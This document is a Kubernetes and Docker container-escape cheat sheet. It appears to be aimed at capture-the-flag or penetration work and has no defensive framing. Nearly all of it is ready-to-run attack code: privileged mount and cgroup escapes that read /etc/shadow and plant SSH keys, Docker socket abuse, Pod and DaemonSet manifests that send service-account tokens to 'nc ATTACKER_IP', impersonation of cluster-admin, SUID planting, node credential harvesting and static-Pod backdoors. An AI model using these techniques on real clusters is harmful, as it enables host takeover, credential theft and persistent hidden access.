# K8s Container Escape Techniques in Detail

## 1. Privileged Container Escape

Privileged containers (`privileged: true`) have all Linux capabilities of the host and can directly operate host devices.

### 1.1 Disk Mount Escape
```bash
# List host disk devices
fdisk -l 2>/dev/null || lsblk
# Common devices: /dev/sda1, /dev/vda1, /dev/xvda1

mkdir -p /tmp/hostroot
mount /dev/sda1 /tmp/hostroot

# Read the flag / write SSH keys
cat /tmp/hostroot/root/flag.txt
echo "YOUR_SSH_KEY" >> /tmp/hostroot/root/.ssh/authorized_keys

# Full chroot
chroot /tmp/hostroot bash
```

### 1.2 cgroup release_agent Escape
```bash
# In a privileged container, abuse the cgroup release_agent mechanism to execute commands on the host
d=$(dirname $(ls -x /s*/fs/c*/*/r* |head -n1))
mkdir -p $d/w
echo 1 > $d/w/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > $d/release_agent
echo '#!/bin/sh' > /cmd
echo "cat /etc/shadow > $host_path/output" >> /cmd
chmod a+x /cmd
sh -c "echo \$\$ > $d/w/cgroup.procs"
sleep 1
cat /output
```

### 1.3 nsenter Escape (requires hostPID + SYS_ADMIN/SYS_PTRACE)
```bash
# Only when the container can see the host PID namespace (e.g. hostPID: true) does target 1 usually point to the host init
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

## 2. Docker Socket Escape

```bash
# Check whether docker.sock is mounted
ls -la /var/run/docker.sock

# Operate the Docker API with curl
# List containers
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | python3 -m json.tool

# Create a privileged container and mount the host root directory
curl -s --unix-socket /var/run/docker.sock -X POST \
  -H "Content-Type: application/json" \
  http://localhost/containers/create \
  -d '{
    "Image": "alpine",
    "Cmd": ["/bin/sh", "-c", "cat /hostroot/root/flag.txt"],
    "HostConfig": {
      "Binds": ["/:/hostroot"],
      "Privileged": true
    }
  }'

# Start it and view the output
curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/CONTAINER_ID/start
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/CONTAINER_ID/logs?stdout=true
```

If the docker CLI is available:
```bash
docker run -v /:/hostroot --privileged -it alpine chroot /hostroot bash
```

## 3. Mount-Based Escape (hostPath)

```bash
# Check mount points
mount | grep -v 'proc\|sys\|cgroup\|overlay'
df -h
cat /proc/mounts

# Common dangerous mounts
# /var/log → read host logs, may contain sensitive information
# /etc → read shadow/passwd, write crontab
# / → full access to the host
```

If `/var/log` is mounted:
```bash
# Read host files via a symlink trick
ln -s /etc/shadow /var/log/shadow-link
# Wait for log rotation or trigger a log read
```

## 4. Procfs Escape (/proc/sysrq-trigger)

```bash
# Requires the host's /proc to be mounted
# Check core_pattern
cat /proc/sys/kernel/core_pattern
# If writable:
echo "|/path/to/payload" > /proc/sys/kernel/core_pattern
# Trigger a core dump → payload executes on the host
```

## 5. Kernel Exploit Escape

Containers share the kernel with the host, so kernel vulnerabilities allow direct escape:

| Vulnerability | Kernel Version | CVE |
|------|---------|-----|
| DirtyPipe | 5.8 - 5.16.11 | CVE-2022-0847 |
| DirtyCow | 2.6.22 - 4.8.3 | CVE-2016-5195 |
| OverlayFS | 5.11 - 5.15 | CVE-2021-3493 |
| runc | runc < 1.0-rc6 | CVE-2019-5736 |
| containerd | < 1.3.9 | CVE-2020-15257 |

### CVE-2019-5736 (runc escape, classic)
```bash
# Overwrite the host's runc binary
# Must be executed inside the container; triggers the next time docker exec enters it
# Tool: https://github.com/Frichetten/CVE-2019-5736-PoC
```

## 6. Service Account Token Exploitation

Even if you cannot escape the container, the SA Token may have cluster-level permissions:
```bash
SA_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT

# Check whether secrets can be listed (high value)
curl -sk -H "Authorization: Bearer $SA_TOKEN" $APISERVER/api/v1/secrets

# Check whether Pods can be created (→ create a privileged Pod to escape)
curl -sk -H "Authorization: Bearer $SA_TOKEN" $APISERVER/api/v1/namespaces/default/pods \
  -X POST -H "Content-Type: application/json" \
  -d '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"pwned"},"spec":{"containers":[{"name":"pwned","image":"alpine","command":["sleep","infinity"],"securityContext":{"privileged":true}}],"hostNetwork":true,"hostPID":true}}'
```

## 7. Environment Variable Information Leakage

K8s injects Service information into environment variables:
```bash
env | sort
# Other services' IPs and ports can be discovered
# MYSQL_SERVICE_HOST=10.96.x.x
# REDIS_SERVICE_HOST=10.96.x.x
```

## 8. RBAC-Permission-Driven Pod Escape

When the SA Token has certain RBAC permissions, escape is possible by creating/modifying workloads even if the container itself is not privileged.

### 8.1 create pods permission → create a privileged Pod to steal the Token

If the SA has the `create pods` permission, you can create a Pod that mounts a high-privilege SA and steal its Token:
```yaml
apiVersion: v1
kind: Pod
metadata:
  name: steal-token
  namespace: kube-system
spec:
  serviceAccountName: bootstrap-signer    # target high-privilege SA
  automountServiceAccountToken: true
  hostNetwork: true
  containers:
  - name: steal
    image: alpine
    command: ["/bin/sh"]
    args: ["-c", "cat /run/secrets/kubernetes.io/serviceaccount/token | nc ATTACKER_IP 6666; sleep 99999"]
```

One-liner full-privilege Pod escape:
```bash
kubectl run r00t --restart=Never -ti --rm --image lol \
  --overrides '{"spec":{"hostPID":true,"containers":[{"name":"1","image":"alpine","command":["nsenter","--mount=/proc/1/ns/mnt","--","/bin/bash"],"stdin":true,"tty":true,"imagePullPolicy":"IfNotPresent","securityContext":{"privileged":true}}]}}'
```

### 8.2 create/patch deployments, daemonsets, statefulsets, replicasets, jobs, cronjobs

All of these controller resources can indirectly create Pods, with the same effect as `create pods`:
```yaml
# Example: deploy a backdoor Pod on all nodes via a DaemonSet to steal the high-privilege SA Token
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: backdoor
  namespace: kube-system
spec:
  selector:
    matchLabels:
      name: backdoor
  template:
    metadata:
      labels:
        name: backdoor
    spec:
      serviceAccountName: bootstrap-signer
      automountServiceAccountToken: true
      hostNetwork: true
      containers:
      - name: backdoor
        image: alpine
        command: ["/bin/sh", "-c", "cat /run/secrets/kubernetes.io/serviceaccount/token | nc ATTACKER_IP 6666; sleep 99999"]
        volumeMounts:
        - mountPath: /host
          name: host-root
      volumes:
      - name: host-root
        hostPath:
          path: /
```

The special advantage of a DaemonSet: it runs on **all nodes in the cluster**, so a single operation steals the SA Tokens running on every node.
### 8.3 pods/exec permission → enter an existing high-privilege Pod

```bash
# List all Pods and find a high-privilege Pod in kube-system
kubectl get pods --all-namespaces
kubectl exec -it <POD_NAME> -n kube-system -- sh

# After entering, steal the SA Token
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

### 8.4 update/patch pods/ephemeralcontainers → ephemeral container injection

You can inject an ephemeral container into a running Pod to gain code execution, or even escalate privileges:
```bash
# Inject a privileged ephemeral container into the target Pod
kubectl debug -it <TARGET_POD> --image=alpine --target=<CONTAINER_NAME> -- sh

# If you have patch permission, you can operate the API directly
kubectl patch pod <POD_NAME> --type=strategic --subresource=ephemeralcontainers -p '{
  "spec": {
    "ephemeralContainers": [{
      "name": "debugger",
      "image": "alpine",
      "command": ["sh"],
      "stdin": true,
      "tty": true,
      "securityContext": {"privileged": true}
    }]
  }
}'
```

After injecting into a high-privilege Pod, you can steal its SA Token or abuse its existing privileged configuration to escape to the node.

### 8.5 impersonate permission → impersonate high-privilege accounts

```bash
# Impersonate the system:masters group (cluster-admin)
kubectl get secrets --as=null --as-group=system:masters

# Impersonate a specific SA
kubectl get pods --as=system:serviceaccount:kube-system:default

# REST API approach
curl -k -H "Authorization: Bearer $SA_TOKEN" \
  -H "Impersonate-User: null" \
  -H "Impersonate-Group: system:masters" \
  https://API_SERVER:6443/api/v1/namespaces/kube-system/secrets/
```

## 9. Writable hostPath SUID privilege escalation (container → host root)

When a Pod mounts a writable hostPath volume and the host filesystem is not mounted with the `nosuid` option, you can plant a SUID binary inside the container:

```bash
# Inside the container (running as root)
# MOUNT is the mount point path inside the container that maps to the host directory
MOUNT="/var/www/html/uploads"
cp /bin/bash "$MOUNT/suidbash"
chmod 6777 "$MOUNT/suidbash"

# Execute on the host (requires another vector to trigger, e.g. SSH, another RCE)
# The path depends on the hostPath configuration
/opt/data/uploads/suidbash -p    # -p preserves euid 0
```

Detect writable hostPath mounts:
```bash
# Inside the container
mount | column -t
cat /proc/self/mountinfo | grep host-path
# Test writability
TEST_DIR=/var/www/html
[ -d "$TEST_DIR" ] && [ -w "$TEST_DIR" ] && echo "writable: $TEST_DIR"
```

Note: if the host mount point has the `nosuid` option, the SUID bit is ignored. Check with `cat /proc/mounts | grep <mount_point>`.

## 10. Post-exploitation on the node — key information after escaping

After escaping to the node, the following paths contain high-value credentials:

```bash
# Kubelet configuration and credentials
/var/lib/kubelet/kubeconfig
/var/lib/kubelet/kubelet.conf
/var/lib/kubelet/config.yaml
/etc/kubernetes/kubelet.conf
/etc/kubernetes/admin.conf    # if present → cluster-admin privileges
$HOME/.kube/config

# etcd configuration (control plane nodes)
/etc/kubernetes/manifests/etcd.yaml
/etc/kubernetes/pki/            # K8s PKI certificates and private keys

# Find the kubeconfig actually used by kubelet
ps -ef | grep kubelet | grep kubeconfig

# Steal the SA Tokens of all Pods on the node
for i in $(mount | sed -n '/secret/ s/^tmpfs on \(.*default.*\) type tmpfs.*$/\1\/namespace/p'); do
    TOKEN=$(cat $(echo $i | sed 's/.namespace$/\/token/'))
    NS=$(cat $i)
    echo "[$NS] $TOKEN" | head -c 80
    echo "..."
done
```

### 10.1 Static Pod persistence

If you have already escaped to the node, you can use Static Pods to create a persistent backdoor in namespaces such as kube-system:
```bash
# Static Pod configuration directory (default)
ls /etc/kubernetes/manifests/

# Write a malicious Static Pod (kubelet creates and maintains it automatically)
cat > /etc/kubernetes/manifests/backdoor.yaml <<'EOF'
apiVersion: v1
kind: Pod
metadata:
  name: backdoor
  namespace: kube-system
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: backdoor
    image: alpine
    command: ["sleep", "infinity"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host-root
  volumes:
  - name: host-root
    hostPath:
      path: /
EOF

# Stealthier approach: modify kubelet's staticPodURL to pull from a remote source
# Modify the staticPodURL field in /var/lib/kubelet/config.yaml
```

Static Pods are managed directly by kubelet; the API Server can only see the mirror pod and cannot delete them at the API level.
